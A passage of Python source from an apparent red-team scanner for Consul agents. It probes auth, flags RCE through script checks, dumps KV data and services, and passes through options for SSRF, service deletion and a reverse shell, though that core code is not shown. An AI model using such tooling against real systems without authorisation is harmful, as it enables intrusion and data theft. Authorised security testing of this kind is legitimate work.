                run_deep_checks=run_deep_checks,
                dump_limit=dump_limit,
            )
        except TypeError as exc:
            if not is_signature_compat_typeerror(exc, expected_keywords={"debug", "run_deep_checks", "dump_limit"}):
                raise
            return _audit_consul_host(
                host,
                port,
                timeout,
                retries,
                token=token,
                username=username,
                password=password,
                do_ssrf=do_ssrf,
                ssrf_urls=ssrf_urls,
                show_keys=show_keys,
                kv_key=kv_key,
                dump_requested=dump_requested,
                dump_all_requested=dump_all_requested,
                show_services=show_services,
                show_agents=show_agents,
                show_checks=show_checks,
                check_dump_id=check_dump_id,
                show_nodes=show_nodes,
                service_name=service_name,
                service_dump_name=service_dump_name,
                agent_dump_name=agent_dump_name,
                node_dump_name=node_dump_name,
                delete_service=delete_service,
                service_args=service_args,
                revshell_enabled=revshell_enabled,
                delete_revshell=delete_revshell,
                revshell_listen=revshell_listen,
                revshell_host=revshell_host,
                revshell_port=revshell_port,
                revshell_payload=revshell_payload,
                revshell_check_id=revshell_check_id,
                preferred_scheme=preferred_scheme,
                dump_limit=dump_limit,
            )

    if debug_emit is None:
        return _invoke()
    _THREAD_LOCAL_DEBUG_EMIT.callback = debug_emit
    try:
        return _invoke()
    finally:
        try:
            delattr(_THREAD_LOCAL_DEBUG_EMIT, "callback")
        except AttributeError:
            pass


def _audit_consul_host(
    host: str,
    port: int,
    timeout: float,
    retries: int,
    *,
    token: str | None,
    username: str | None,
    password: str | None,
    do_ssrf: bool,
    ssrf_urls: list[str],
    show_keys: bool,
    kv_key: str | None,
    dump_requested: bool,
    dump_all_requested: bool,
    show_services: bool,
    show_agents: bool,
    show_checks: bool,
    check_dump_id: str | None,
    show_nodes: bool,
    service_name: str | None,
    service_dump_name: str | None,
    agent_dump_name: str | None,
    node_dump_name: str | None,
    delete_service: bool,
    service_args: str | None,
    revshell_enabled: bool,
    delete_revshell: bool,
    revshell_listen: bool,
    revshell_host: str | None,
    revshell_port: int | None,
    revshell_payload: str | None,
    revshell_check_id: str | None,
    preferred_scheme: str | None = None,
    debug: bool = False,
    run_deep_checks: bool = True,
    dump_limit: int | None = None,
) -> dict[str, Any]:
    attempts = max(1, retries + 1)
    last_error = "connection failed"
    debug_events: list[str] = []
    stages: list[dict[str, Any]] = []
    stage_durations_ms: dict[str, int] = {}
    stage_attempts: dict[str, int] = {}
    stage_failed_at: str | None = None
    debug_events_streamed = False

    def _debug(message: str) -> None:
        nonlocal debug_events_streamed
        if not debug:
            return
        debug_line = f"{host}:{port} {message}"
        debug_events.append(debug_line)
        emitter = _get_thread_debug_emitter()
        if emitter is not None:
            emitter(debug_line)
            debug_events_streamed = True

    def _debug_retry_decision(
        stage_name: str,
        *,
        attempt: int,
        max_attempts: int,
        delay_s: float,
        reason: str | None,
    ) -> None:
        reason_text = str(reason or "").strip() or "-"
        _debug(
            f"retry_decision stage={stage_name} attempt={attempt}/{max_attempts} "
            f"backoff={delay_s:.2f}s reason={reason_text}"
        )

    def _stage_trace(
        stage_name: str,
        *,
        attempt: int,
        started_at: float,
        result: str,
        error: str | None = None,
    ) -> None:
        nonlocal stage_failed_at
        # A trace is emitted only after the stage was actually executed.  Very
        # fast probes can complete inside one monotonic clock tick, but a zero
        # duration is reserved by the telemetry contract for explicit skips.
        duration_ms = max(1, int((time.monotonic() - started_at) * 1000))
        stage_attempts[stage_name] = max(int(stage_attempts.get(stage_name, 0)), int(attempt))
        stage_durations_ms[stage_name] = int(stage_durations_ms.get(stage_name, 0)) + duration_ms
        entry = {
            "stage_name": stage_name,
            "attempt": int(attempt),
            "duration_ms": int(duration_ms),
            "result": str(result),
            "error": str(error or "").strip() or None,
        }
        stages.append(entry)
        if stage_failed_at is None and result in {"fail", "timeout"}:
            stage_failed_at = stage_name
        _debug(
            f"stage_trace stage_name={stage_name} attempt={attempt} duration_ms={duration_ms} "
            f"result={result} error={str(error or '-').strip() or '-'}"
        )

    def _emit_stage_timing_summary(*, status: str, attempts_done: int, max_attempts: int) -> None:
        def _duration(stage_name: str) -> str:
            raw = stage_durations_ms.get(stage_name)
            if isinstance(raw, int):
                return f"{raw}ms"
            return "-"

        def _attempt_count(stage_name: str) -> int:
            raw = stage_attempts.get(stage_name)
            return int(raw) if isinstance(raw, int) else 0

        _debug(
            f"stage_timing_summary status={status} attempts={attempts_done}/{max_attempts} "
            f"detect={_duration(_STAGE_DETECT_PROTOCOL)} "
            f"auth={_duration(_STAGE_AUTH_INFERENCE)} "
            f"capabilities={_duration(_STAGE_ACCESS_CAPABILITIES)} "
            f"data={_duration(_STAGE_DATA)} "
            f"stage_attempts="
            f"detect:{_attempt_count(_STAGE_DETECT_PROTOCOL)},"
            f"auth:{_attempt_count(_STAGE_AUTH_INFERENCE)},"
            f"capabilities:{_attempt_count(_STAGE_ACCESS_CAPABILITIES)},"
            f"data:{_attempt_count(_STAGE_DATA)}"
        )

    def _record(payload: dict[str, Any], *, attempts_done: int, max_attempts: int) -> dict[str, Any]:
        if debug:
            _emit_stage_timing_summary(
                status=str(payload.get("status") or "fail"),
                attempts_done=attempts_done,
                max_attempts=max_attempts,
            )
        record = dict(payload)
        record["attempts"] = int(attempts_done)
        record["max_attempts"] = int(max_attempts)
        record["stages"] = list(stages)
        record["stage_failed_at"] = stage_failed_at
        record["stage_durations_ms"] = dict(stage_durations_ms)
        record["stage_attempts"] = dict(stage_attempts)
        record["debug_events"] = list(debug_events) if debug else []
        record["debug_events_streamed"] = bool(debug_events_streamed)
        return record

    for attempt in range(attempts):
        started = time.monotonic()
        _debug(f"attempt={attempt + 1}/{attempts} start timeout={timeout}s")
        stage1_started = time.monotonic()
        try:
            is_consul, scheme, insecure_effective, tls_auto_insecure, leader, probe_error = _probe_consul_scheme(
                host,
                port,
                timeout,
                preferred_scheme=preferred_scheme,
            )
            if not is_consul:
                status = "fail" if probe_error else "not_consul"
                _stage_trace(
                    _STAGE_DETECT_PROTOCOL,
                    attempt=attempt + 1,
                    started_at=stage1_started,
                    result=status,
                    error=probe_error,
                )
                return _record(
                    {
                        "timestamp": utc_now_iso(),
                        "host": host,
                        "port": port,
                        "is_consul": False,
                        "status": status,
                        "scheme": None,
                        "insecure_effective": False,
                        "tls_auto_insecure": False,
                        "leader": None,
                        "version": None,
                        "anonymous_scopes": {},
                        "auth_mode": None,
                        "auth_valid": None,
                        "auth_scopes": {},
                        "auth_error": None,
                        "anonymous_self_ok": None,
                        "anonymous_self_error": None,
                        "local_script_checks": None,
                        "remote_script_checks": None,
                        "rce": False,
                        "ssrf_enabled": bool(do_ssrf),
                        "ssrf_results": [],
                        "script_revshell": None,
                        "keys_requested": bool(show_keys),
                        "kv_key_requested": kv_key,
                        "dump_requested": bool(dump_requested),
                        "dump_all_requested": bool(dump_all_requested),
                        "kv_keys_list": None,
                        "kv_keys_error": None,
                        "kv_dump_items": None,
                        "kv_dump_error": None,
                        "services_list_requested": bool(show_services),
                        "service_dump_name": service_dump_name,
                        "services_list_source": None,
                        "services_list": None,
                        "services_list_error": None,
                        "service_instances": None,
                        "service_instances_errors": None,
                        "agents_list_requested": bool(show_agents),
                        "agent_dump_name": agent_dump_name,
                        "agents_list_source": None,
                        "agents_list": None,
                        "agents_list_error": None,
                        "checks_list_requested": bool(show_checks),
                        "check_dump_id": check_dump_id,
                        "checks_list_source": None,
                        "checks_list": None,
                        "checks_list_error": None,
                        "nodes_list_requested": bool(show_nodes),
                        "node_dump_name": node_dump_name,
                        "nodes_list_source": None,
                        "nodes_list": None,
                        "nodes_list_error": None,
                        "service_result": None,
                        "service_args": service_args,
                        "error": probe_error or "not a Consul API",
                        "elapsed_ms": max(1, int((time.monotonic() - started) * 1000)),
                        "auth_required": None,
                    },
                    attempts_done=attempt + 1,
                    max_attempts=attempts,
                )

            assert scheme is not None
            _stage_trace(
                _STAGE_DETECT_PROTOCOL,
                attempt=attempt + 1,
                started_at=stage1_started,
                result="ok",
                error=None,
            )

            stage2_started = time.monotonic()
            anonymous_scopes = _consul_access_matrix(
                host, port, timeout, scheme=scheme, insecure=insecure_effective, headers=None
            )
            anonymous_self = _agent_self_probe(
                host, port, timeout, scheme=scheme, insecure=insecure_effective, headers=None
            )
            auth_headers = _consul_headers(token, username, password)
            auth_mode = None
            auth_valid: bool | None = None
            auth_error: str | None = None
            auth_scopes: dict[str, Any] = {}
            auth_self: dict[str, Any] | None = None
            auth_identity: dict[str, Any] | None = None
            if token:
                auth_mode = "token"
            elif username is not None or password is not None:
                auth_mode = "basic"

            if auth_mode:
                auth_scopes = _consul_access_matrix(
                    host, port, timeout, scheme=scheme, insecure=insecure_effective, headers=auth_headers
                )
                auth_self = _agent_self_probe(
                    host, port, timeout, scheme=scheme, insecure=insecure_effective, headers=auth_headers
                )
                if auth_mode == "token":
                    auth_identity = _acl_token_self_probe(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=auth_headers,
                    )
                    identity_ok = auth_identity.get("ok")
                    auth_valid = identity_ok if isinstance(identity_ok, bool) else None
                    if auth_valid is not True and auth_identity.get("error"):
                        auth_error = str(auth_identity.get("error"))
                else:
                    auth_valid = _basic_credential_verdict(anonymous_scopes, auth_scopes, anonymous_self, auth_self)
                    if auth_valid is False and _no_scopes_ok(auth_scopes):
                        for scope_name in _CONSUL_SCOPE_NAMES:
                            scope_item = auth_scopes.get(scope_name) or {}
                            if scope_item.get("error"):
                                auth_error = str(scope_item.get("error"))
                                break
                    if auth_error is None and isinstance(auth_self, dict) and auth_self.get("error"):
                        auth_error = str(auth_self.get("error"))

            version = None
            local_script_checks = None
            remote_script_checks = None
            for candidate in (anonymous_self, auth_self or {}):
                if not isinstance(candidate, dict):
                    continue
                if (
                    version is None
                    and isinstance(candidate.get("version"), str)
                    and str(candidate.get("version")).strip()
                ):
                    version = str(candidate.get("version")).strip()
                if local_script_checks is None:
                    local_script_checks = candidate.get("local_script_checks")
                if remote_script_checks is None:
                    remote_script_checks = candidate.get("remote_script_checks")
            rce = _script_check_rce_potential(local_script_checks, remote_script_checks)
            auth_required = _auth_required_from_scopes(
                {"anonymous_self_ok": anonymous_self.get("ok"), "anonymous_self_error": anonymous_self.get("error")},
                anonymous_scopes,
            )
            service_status = _consul_service_status(
                anonymous_scopes,
                auth_mode=auth_mode,
                auth_valid=auth_valid,
                auth_required=auth_required,
            )
            if http_auth_header_context().custom_header_names:
                _debug(
                    _custom_header_scope_fields(
                        anonymous_scopes, anonymous_self, auth_scopes, auth_headers, auth_mode, auth_valid
                    )["auth_inference_error"]
                )
            _stage_trace(
                _STAGE_AUTH_INFERENCE,
                attempt=attempt + 1,
                started_at=stage2_started,
                result=service_status,
                error=auth_error,
            )

            base_record: dict[str, Any] = {
                "timestamp": utc_now_iso(),
                "host": host,
                "port": port,
                "is_consul": True,
                "status": service_status,
                "scheme": scheme,
                "insecure_effective": bool(insecure_effective),
                "tls_auto_insecure": bool(tls_auto_insecure),
                "leader": leader,
                "version": version,
                "anonymous_scopes": anonymous_scopes,
                "auth_mode": auth_mode,
                "auth_valid": auth_valid,
                "auth_scopes": auth_scopes,
                "auth_error": auth_error,
                "auth_identity": auth_identity,
                "auth_identity_ok": auth_identity.get("ok") if auth_identity else None,
                "auth_identity_error": auth_identity.get("error") if auth_identity else None,
                "anonymous_self_ok": anonymous_self.get("ok"),
                "anonymous_self_error": anonymous_self.get("error"),
                **_custom_header_scope_fields(
                    anonymous_scopes, anonymous_self, auth_scopes, auth_headers, auth_mode, auth_valid
                ),
                "local_script_checks": local_script_checks,
                "remote_script_checks": remote_script_checks,
                "rce": rce,
                "ssrf_enabled": bool(do_ssrf),
                "ssrf_results": [],
                "script_revshell": None,
                "keys_requested": bool(show_keys),
                "kv_key_requested": kv_key,
                "dump_requested": bool(dump_requested),
                "dump_all_requested": bool(dump_all_requested),
                "kv_keys_list": None,
                "kv_keys_error": None,
                "kv_dump_items": None,
                "kv_dump_error": None,
                "services_list_requested": bool(show_services),
                "service_dump_name": service_dump_name,
                "services_list_source": None,
                "services_list": None,
                "services_list_error": None,
                "service_instances": None,
                "service_instances_errors": None,
                "agents_list_requested": bool(show_agents),
                "agent_dump_name": agent_dump_name,
                "agents_list_source": None,
                "agents_list": None,
                "agents_list_error": None,
                "checks_list_requested": bool(show_checks),
                "check_dump_id": check_dump_id,
                "checks_list_source": None,
                "checks_list": None,
                "checks_list_error": None,
                "nodes_list_requested": bool(show_nodes),
                "node_dump_name": node_dump_name,
                "nodes_list_source": None,
                "nodes_list": None,
                "nodes_list_error": None,
                "service_result": None,
                "service_args": service_args,
                "error": None if service_status in {"open_no_auth", "valid_credentials"} else auth_error,
                "elapsed_ms": max(1, int((time.monotonic() - started) * 1000)),
                "auth_required": auth_required,
            }

            if not run_deep_checks:
                _debug(f"attempt={attempt + 1}/{attempts} detect-only result={service_status}")
                return _record(base_record, attempts_done=attempt + 1, max_attempts=attempts)

            if service_status not in {"open_no_auth", "valid_credentials", "invalid_credentials_anonymous", "detected"}:
                return _record(base_record, attempts_done=attempt + 1, max_attempts=attempts)

            stage3_started = time.monotonic()
            _stage_trace(
                _STAGE_ACCESS_CAPABILITIES,
                attempt=attempt + 1,
                started_at=stage3_started,
                result="ok",
                error=None,
            )

            stage4_started = time.monotonic()
            deep_record = _audit_consul_host_core(
                host,
                port,
                timeout,
                retries,
                token=token,
                username=username,
                password=password,
                do_ssrf=do_ssrf,
                ssrf_urls=ssrf_urls,
                show_keys=show_keys,
                kv_key=kv_key,
                dump_requested=dump_requested,
                dump_all_requested=dump_all_requested,
                show_services=show_services,
                show_agents=show_agents,
                show_checks=show_checks,
                check_dump_id=check_dump_id,
                show_nodes=show_nodes,
                service_name=service_name,
                service_dump_name=service_dump_name,
                agent_dump_name=agent_dump_name,
                node_dump_name=node_dump_name,
                delete_service=delete_service,
                service_args=service_args,
                revshell_enabled=revshell_enabled,
                delete_revshell=delete_revshell,
                revshell_listen=revshell_listen,
                revshell_host=revshell_host,
                revshell_port=revshell_port,
                revshell_payload=revshell_payload,
                revshell_check_id=revshell_check_id,
                preferred_scheme=preferred_scheme,
                dump_limit=dump_limit,
            )
            if not bool(deep_record.get("is_consul")):
                deep_error = str(deep_record.get("error") or "deep check failed").strip()
                _stage_trace(
                    _STAGE_DATA,
                    attempt=attempt + 1,
                    started_at=stage4_started,
                    result="fail",
                    error=deep_error,
                )
                fallback_record = dict(base_record)
                fallback_record["error"] = deep_error
                fallback_record["elapsed_ms"] = max(1, int((time.monotonic() - started) * 1000))
                return _record(fallback_record, attempts_done=attempt + 1, max_attempts=attempts)

            _stage_trace(
                _STAGE_DATA,
                attempt=attempt + 1,
                started_at=stage4_started,
                result="ok",
                error=None,
            )
            final_record = dict(deep_record)
            if str(final_record.get("status") or "").strip() in {"", "ok"}:
                final_record["status"] = service_status
            final_record["auth_required"] = auth_required
            final_record["elapsed_ms"] = max(1, int((time.monotonic() - started) * 1000))
            return _record(final_record, attempts_done=attempt + 1, max_attempts=attempts)
        except (OSError, ValueError) as exc:
            last_error = str(exc)
            _stage_trace(
                _STAGE_DETECT_PROTOCOL,
                attempt=attempt + 1,
                started_at=stage1_started,
                result="fail",
                error=last_error,
            )
            if attempt >= attempts - 1:
                break
            delay = _retry_delay(attempt)
            _debug_retry_decision(
                _STAGE_DETECT_PROTOCOL,
                attempt=attempt + 1,
                max_attempts=attempts,
                delay_s=delay,
                reason=last_error,
            )
            time.sleep(delay)

    return _record(
        {
            "timestamp": utc_now_iso(),
            "host": host,
            "port": port,
            "is_consul": False,
            "status": "fail",
            "scheme": None,
            "insecure_effective": False,
            "tls_auto_insecure": False,
            "leader": None,
            "version": None,
            "anonymous_scopes": {},
            "auth_mode": None,
            "auth_valid": None,
            "auth_scopes": {},
            "auth_error": None,
            "anonymous_self_ok": None,
            "anonymous_self_error": None,
            "local_script_checks": None,
            "remote_script_checks": None,
            "rce": False,
            "ssrf_enabled": bool(do_ssrf),
            "ssrf_results": [],
            "keys_requested": bool(show_keys),
            "kv_key_requested": kv_key,
            "dump_requested": bool(dump_requested),
            "dump_all_requested": bool(dump_all_requested),
            "kv_keys_list": None,
            "kv_keys_error": None,
            "kv_dump_items": None,
            "kv_dump_error": None,
            "services_list_requested": bool(show_services),
            "service_dump_name": service_dump_name,
            "services_list_source": None,
            "services_list": None,
            "services_list_error": None,
            "service_instances": None,
            "service_instances_errors": None,
            "agents_list_requested": bool(show_agents),
            "agent_dump_name": agent_dump_name,
            "agents_list_source": None,
            "agents_list": None,
            "agents_list_error": None,
            "checks_list_requested": bool(show_checks),
            "check_dump_id": check_dump_id,
            "checks_list_source": None,
            "checks_list": None,
            "checks_list_error": None,
            "nodes_list_requested": bool(show_nodes),
            "node_dump_name": node_dump_name,
            "nodes_list_source": None,
            "nodes_list": None,
            "nodes_list_error": None,
            "service_result": None,
            "service_args": service_args,
            "script_revshell": None,
            "auth_required": None,
            "error": _friendly_error_text(last_error or "connection failed"),
            "elapsed_ms": None,
        },
        attempts_done=attempts,
        max_attempts=attempts,
    )


def _merge_stage2_record(detect_record: dict[str, Any], deep_record: dict[str, Any]) -> dict[str, Any]:
    merged = dict(detect_record)

    detect_debug_events = detect_record.get("debug_events")
    deep_debug_events = deep_record.get("debug_events")
    merged_debug_events: list[str] = []
    if isinstance(detect_debug_events, list):
        for item in detect_debug_events:
            if isinstance(item, str) and item.strip():
                merged_debug_events.append(item)
    if isinstance(deep_debug_events, list):
        for item in deep_debug_events:
            if isinstance(item, str) and item.strip():
                merged_debug_events.append(item)
    merged["debug_events"] = merged_debug_events
    merged["debug_events_streamed"] = bool(detect_record.get("debug_events_streamed")) or bool(
        deep_record.get("debug_events_streamed")
    )

    deep_fields = (
        "status",
        "scheme",
        "insecure_effective",
        "tls_auto_insecure",
        "leader",
        "version",
        "anonymous_scopes",
        "auth_mode",
        "auth_valid",
        "auth_scopes",
        "auth_error",
        "auth_identity",
        "auth_identity_ok",
        "auth_identity_error",
        "anonymous_self_ok",
        "anonymous_self_error",
        "local_script_checks",
        "remote_script_checks",
        "rce",
        "ssrf_results",
        "script_revshell",
        "kv_keys_list",
        "kv_keys_error",
        "kv_dump_items",
        "kv_dump_error",
        "services_list_source",
        "services_list",
        "services_list_error",
        "service_instances",
        "service_instances_errors",
        "agents_list_source",
        "agents_list",
        "agents_list_error",
        "checks_list_source",
        "checks_list",
        "checks_list_error",
        "nodes_list_source",
        "nodes_list",
        "nodes_list_error",
        "service_result",
        "error",
        "auth_required",
        "elapsed_ms",
        "attempts",
        "max_attempts",
        "stages",
        "stage_failed_at",
        "stage_durations_ms",
        "stage_attempts",
    )
    for field in deep_fields:
        merged[field] = deep_record.get(field)
    for field in (
        "http_auth_context",
        "auth_inference_error",
        "custom_header_scopes",
        "custom_header_self",
        "custom_header_auth_scopes",
        "inventory_source",
        "credential_state",
        "credential_verification_reason",
    ):
        if field in deep_record:
            merged[field] = deep_record[field]
    return merged


def _cx_prefix(record: dict[str, Any]) -> str:
    host = _clip(str(record.get("host") or "-"), 64)
    port = str(record.get("port") or "-")
    return f"{_CONSUL_TAG:<8}\t{host}\t{port}\t"


def _detect_line(record: dict[str, Any], output_format: str) -> str:
    if output_format == "json":
        return json.dumps(record, ensure_ascii=False)

    prefix = _cx_prefix(record)
    if not bool(record.get("is_consul")):
        status = str(record.get("status") or "fail")
        if status == "not_consul":
            return f"{prefix} [-] not a Consul API"
        return f"{prefix} [!] connection failed err={_clip(str(record.get('error') or 'connection failed'), 96)}"

    anon_scopes = as_dict(record.get("anonymous_scopes"))
    auth_required = _auth_required_from_scopes(record, anon_scopes)
    version = str(record.get("version") or "-")
    rce = record.get("rce")
    rce_text = f" (rce:{rce})" if type(rce) is bool else " (rce:unknown)" if "rce" in record else ""
    inventory = f" {_detect_scope_counts_suffix(anon_scopes)}" if auth_required is False else ""
    return f"{prefix} [*] Consul Agent (auth required:{_bool_text(auth_required)}){inventory}{rce_text} (version:{version})"


def _summary_line(record: dict[str, Any]) -> str | None:
    if not bool(record.get("is_consul")):
        return None

    if record.get("http_auth_context"):
        return None
    anonymous_scopes = as_dict(record.get("anonymous_scopes"))
    if _anonymous_acl_denied_with_filtered_empty(record, anonymous_scopes):
        return None
    if _all_scopes_ok(anonymous_scopes):
        return None
    if _no_scopes_ok(anonymous_scopes):
        return None

    line = "[!] anonymous partial access"
    line += f" {_scope_bools_suffix(anonymous_scopes)}"
    line += f" {_scope_counts_suffix(anonymous_scopes)}"
    return line


def _auth_summary_line(record: dict[str, Any]) -> str | None:
    auth_mode = str(record.get("auth_mode") or "").strip()
    if not auth_mode:
        return None

    auth_valid = record.get("auth_valid")
    auth_scopes = as_dict(record.get("auth_scopes"))
    auth_error = str(record.get("auth_error") or "").strip()
    if auth_mode == "token":
        label = "token auth"
    else:
        label = f"{record.get('_username_display', '')}:{record.get('_password_display', '')}"
        if label == ":":
            label = "basic auth"
    if auth_valid is True:
        return f"[+] {label} {_scope_counts_suffix(auth_scopes)}"
    line = f"{'[-]' if auth_valid is False else '[*]'} {label} {'failed' if auth_valid is False else 'unverified'}"
    if auth_valid is None and record.get("http_auth_context"):
        return line + " (reason:custom HTTP authentication headers)"
    if auth_valid is None and not auth_error:
        auth_error = "credential proof unavailable"
    if auth_error:
        if auth_mode == "token" and auth_error == "Consul ACL token not found":
            line += " (Token not found)"
        else:
            line += f" err={_clip(auth_error, 80)}"
    if auth_scopes and auth_valid is not False:
        line += f" {_scope_bools_suffix(auth_scopes)}"
    return line


def _detail_lines(record: dict[str, Any], output_format: str, *, debug: bool = False) -> list[str]:
    if output_format == "json" or not bool(record.get("is_consul")):
        return []

    prefix = _cx_prefix(record)
    lines: list[str] = []

    request_scopes = as_dict(record.get("custom_header_scopes") or record.get("anonymous_scopes"))
    if request_scopes:
        for item in _scope_status_detail_lines(prefix, request_scopes, debug=debug):
            lines.append(item)

    if debug:
        scheme = str(record.get("scheme") or "").strip()
        tls_auto = bool(record.get("tls_auto_insecure"))
        if scheme:
            line = f"{prefix} [*] Transport (scheme:{scheme})"
            if tls_auto:
                line += " (tls_auto_insecure:True)"
            lines.append(line)

        local_flag = record.get("local_script_checks")
        remote_flag = record.get("remote_script_checks")
        if local_flag is not None or remote_flag is not None:
            lines.append(
                f"{prefix} [*] Agent Config "
                f"(local_script_checks:{_bool_text(local_flag)}) "
                f"(remote_script_checks:{_bool_text(remote_flag)})"
            )
        if bool(record.get("rce")):
            if record.get("rce_probe_performed") is True:
                lines.append(f"{prefix} [!] RCE confirmed (command verified)")
            elif local_flag is True and remote_flag is True:
                lines.append(f"{prefix} [!] RCE! (EnableLocalScriptChecks:True) (EnableRemoteScriptChecks:True)")

    auth_scopes = as_dict(record.get("auth_scopes"))
    if auth_scopes and record.get("auth_valid") is not False:
        for item in _scope_status_detail_lines(prefix, auth_scopes, debug=debug):
            lines.append(item)

    dump_requested = bool(record.get("dump_requested"))
    dump_all_requested = bool(record.get("dump_all_requested"))
    kv_key_requested = str(record.get("kv_key_requested") or "").strip()
    if bool(record.get("keys_requested")) and not dump_requested:
        kv_keys = record.get("kv_keys_list")
        kv_keys_error = str(record.get("kv_keys_error") or "").strip()
        lines.append(f"{prefix} [*] KV Keys")
        if isinstance(kv_keys, list):
            if not kv_keys:
                lines.append(f"{prefix} <no keys>")
            for key_name in kv_keys:
                key_text = str(key_name or "").strip()
                if key_text:
                    lines.append(f"{prefix} {key_text}")
        elif kv_keys_error:
            lines.append(f"{prefix} [-] keys unavailable err={_clip(kv_keys_error, 120)}")
        else:
            lines.append(f"{prefix} [-] keys unavailable")

    if dump_requested and (dump_all_requested or kv_key_requested or bool(record.get("keys_requested"))):
        kv_dump = record.get("kv_dump_items")
        kv_dump_error = str(record.get("kv_dump_error") or "").strip()
        header = f"{prefix} [*] KV Dump"
        if kv_key_requested:
            header += f" (key:{kv_key_requested})"
        lines.append(header)
        if isinstance(kv_dump, list):
            if not kv_dump:
                if kv_key_requested:
                    lines.append(f"{prefix} <key not found>")
                else:
                    lines.append(f"{prefix} <no keys>")
            for item in kv_dump:
                if not isinstance(item, dict):
                    continue
                key_text = str(item.get("key") or "").strip()
                if not key_text:
                    continue
                value_text = str(item.get("value") or "")
                value_rendered = value_text if value_text else "<empty>"
                lines.append(f"{prefix} {key_text}={value_rendered}")
        elif kv_dump_error:
            lines.append(f"{prefix} [-] kv dump unavailable err={_clip(kv_dump_error, 120)}")
        else:
            lines.append(f"{prefix} [-] kv dump unavailable")

    if bool(record.get("services_list_requested")):
        services_items = record.get("services_list")
        services_error = str(record.get("services_list_error") or "").strip()
        services_source = str(record.get("services_list_source") or "").strip()
        service_dump_name = str(record.get("service_dump_name") or "").strip()
        service_instances_map = as_dict(record.get("service_instances"))
        service_instances_errors = as_dict(record.get("service_instances_errors"))
        source_suffix = f" (source:{services_source})" if debug and services_source else ""
        filter_suffix = f" (service:{service_dump_name})" if service_dump_name else ""
        lines.append(f"{prefix} [*] Services{filter_suffix}{source_suffix}")
        if isinstance(services_items, list):
            if not services_items:
                lines.append(f"{prefix} <service not found>" if service_dump_name else f"{prefix} <no services>")
            for item in services_items:
                if not isinstance(item, dict):
                    continue
                name = str(item.get("name") or "").strip()
                if not name:
                    continue
                if dump_requested:
                    details_error = str(service_instances_errors.get(name) or "").strip()
                    details_items = service_instances_map.get(name)
                    if isinstance(details_items, list):
                        if not details_items:
                            lines.append(f"{prefix} {name}")
                            lines.append(f"{prefix} <no service instances>")
                            continue
                        for instance in details_items:
                            if not isinstance(instance, dict):
                                continue
                            node_name = str(instance.get("node_name") or "-")
                            node_addr = str(instance.get("node_address") or "-")
                            node_dc = str(instance.get("node_datacenter") or "-")
                            svc_addr = str(instance.get("service_address") or "-")
                            svc_port = str(instance.get("service_port") or "-")
                            svc_id = str(instance.get("service_id") or "-")
                            lines.append(f"{prefix} {name}")
                            lines.append(f"{prefix} node={node_name}")
                            lines.append(f"{prefix} node_addr={node_addr}")
                            lines.append(f"{prefix} dc={node_dc}")
                            lines.append(f"{prefix} service_addr={svc_addr}")
                            lines.append(f"{prefix} port={svc_port}")
                            lines.append(f"{prefix} id={svc_id}")

                            meta = instance.get("meta")
                            if isinstance(meta, dict) and meta:
                                lines.append(f"{prefix} [*] Meta (service:{name}) (id:{svc_id}) (node:{node_name})")
                                for k, v in sorted(meta.items(), key=lambda kv: str(kv[0]).lower()):
                                    key_text = str(k).strip()
                                    if not key_text:
                                        continue
                                    value_text = str(v).strip()
                                    if key_text == "redposture_args":
                                        lines.append(f"{prefix} args={value_text}")
                                    else:
                                        lines.append(f"{prefix} meta.{key_text}={value_text}")

                            checks = instance.get("checks")
                            if isinstance(checks, list) and checks:
                                lines.append(
                                    f"{prefix} [*] Checks (service:{name}) (id:{svc_id}) "
                                    f"(node:{node_name}) (count:{len(checks)})"
                                )
                                for check in checks:
                                    if not isinstance(check, dict):
                                        continue
                                    check_id = str(check.get("check_id") or "-")
                                    check_name = str(check.get("name") or "-")
                                    status_text = str(check.get("status") or "-")
                                    lines.append(f"{prefix} check_id={check_id}")
                                    if check_name and check_name != "-":
                                        lines.append(f"{prefix} check_name={check_name}")
                                    lines.append(f"{prefix} status={status_text}")

                                    for field in (
                                        "script",
                                        "type",
                                        "namespace",
                                        "partition",
                                        "http",
                                        "tcp",
                                        "grpc",
                                        "method",
                                    ):
                                        value = str(check.get(field) or "").strip()
                                        if value:
                                            lines.append(f"{prefix} {field}={value}")

                                    args = check.get("args")
                                    if isinstance(args, list) and args:
                                        for idx, arg in enumerate(args):
                                            lines.append(f"{prefix} arg[{idx}]={str(arg)}")

                                    for field in ("interval", "timeout", "ttl", "deregister_after"):
                                        value = str(check.get(field) or "").strip()
                                        if value:
                                            lines.append(f"{prefix} {field}={value}")

                                    notes = str(check.get("notes") or "").strip()
                                    if notes:
                                        lines.append(f"{prefix} notes={_normalize_inline_text(notes)}")
                                    definition_raw = str(check.get("definition_raw") or "").strip()
                                    if definition_raw:
                                        lines.append(f"{prefix} definition={definition_raw}")
                                    output = str(check.get("output") or "").strip()
                                    if output:
                                        lines.append(f"{prefix} output={_normalize_inline_text(output)}")
                            else:
                                lines.append(f"{prefix} <no checks>")
                        continue
                    if details_error:
                        lines.append(f"{prefix} {name}")
                        lines.append(f"{prefix} [-] service details unavailable err={_clip(details_error, 120)}")
                        continue
                lines.append(f"{prefix} {name}")
        elif services_error:
            lines.append(f"{prefix} [-] services unavailable err={_clip(services_error, 120)}")
        else:
            lines.append(f"{prefix} [-] services unavailable")

    if bool(record.get("agents_list_requested")):
        agents_items = record.get("agents_list")
        agents_error = str(record.get("agents_list_error") or "").strip()
        agents_source = str(record.get("agents_list_source") or "").strip()
        agent_dump_name = str(record.get("agent_dump_name") or "").strip()
        source_suffix = f" (source:{agents_source})" if debug and agents_source else ""
        filter_suffix = f" (agent:{agent_dump_name})" if agent_dump_name else ""
        lines.append(f"{prefix} [*] Agents{filter_suffix}{source_suffix}")
        if isinstance(agents_items, list):
            if not agents_items:
                lines.append(f"{prefix} <agent not found>" if agent_dump_name else f"{prefix} <no agents>")
            for item in agents_items:
                if not isinstance(item, dict):
                    continue
                name = str(item.get("name") or "").strip()
                if not name:
                    continue
                if dump_requested:
                    addr = str(item.get("addr") or "-")
                    dc = str(item.get("dc") or "-")
                    role = str(item.get("role") or "-")
                    port = str(item.get("port") or "-")
                    status = str(item.get("status") or "-")
                    lines.append(
                        f"{prefix} {name} (addr:{addr}) (port:{port}) (dc:{dc}) (role:{role}) (status:{status})"
                    )
                else:
                    lines.append(f"{prefix} {name}")
        elif agents_error:
            lines.append(f"{prefix} [-] agents unavailable err={_clip(agents_error, 120)}")
        else:
            lines.append(f"{prefix} [-] agents unavailable")

    if bool(record.get("checks_list_requested")):
        checks_items = record.get("checks_list")
        checks_error = str(record.get("checks_list_error") or "").strip()
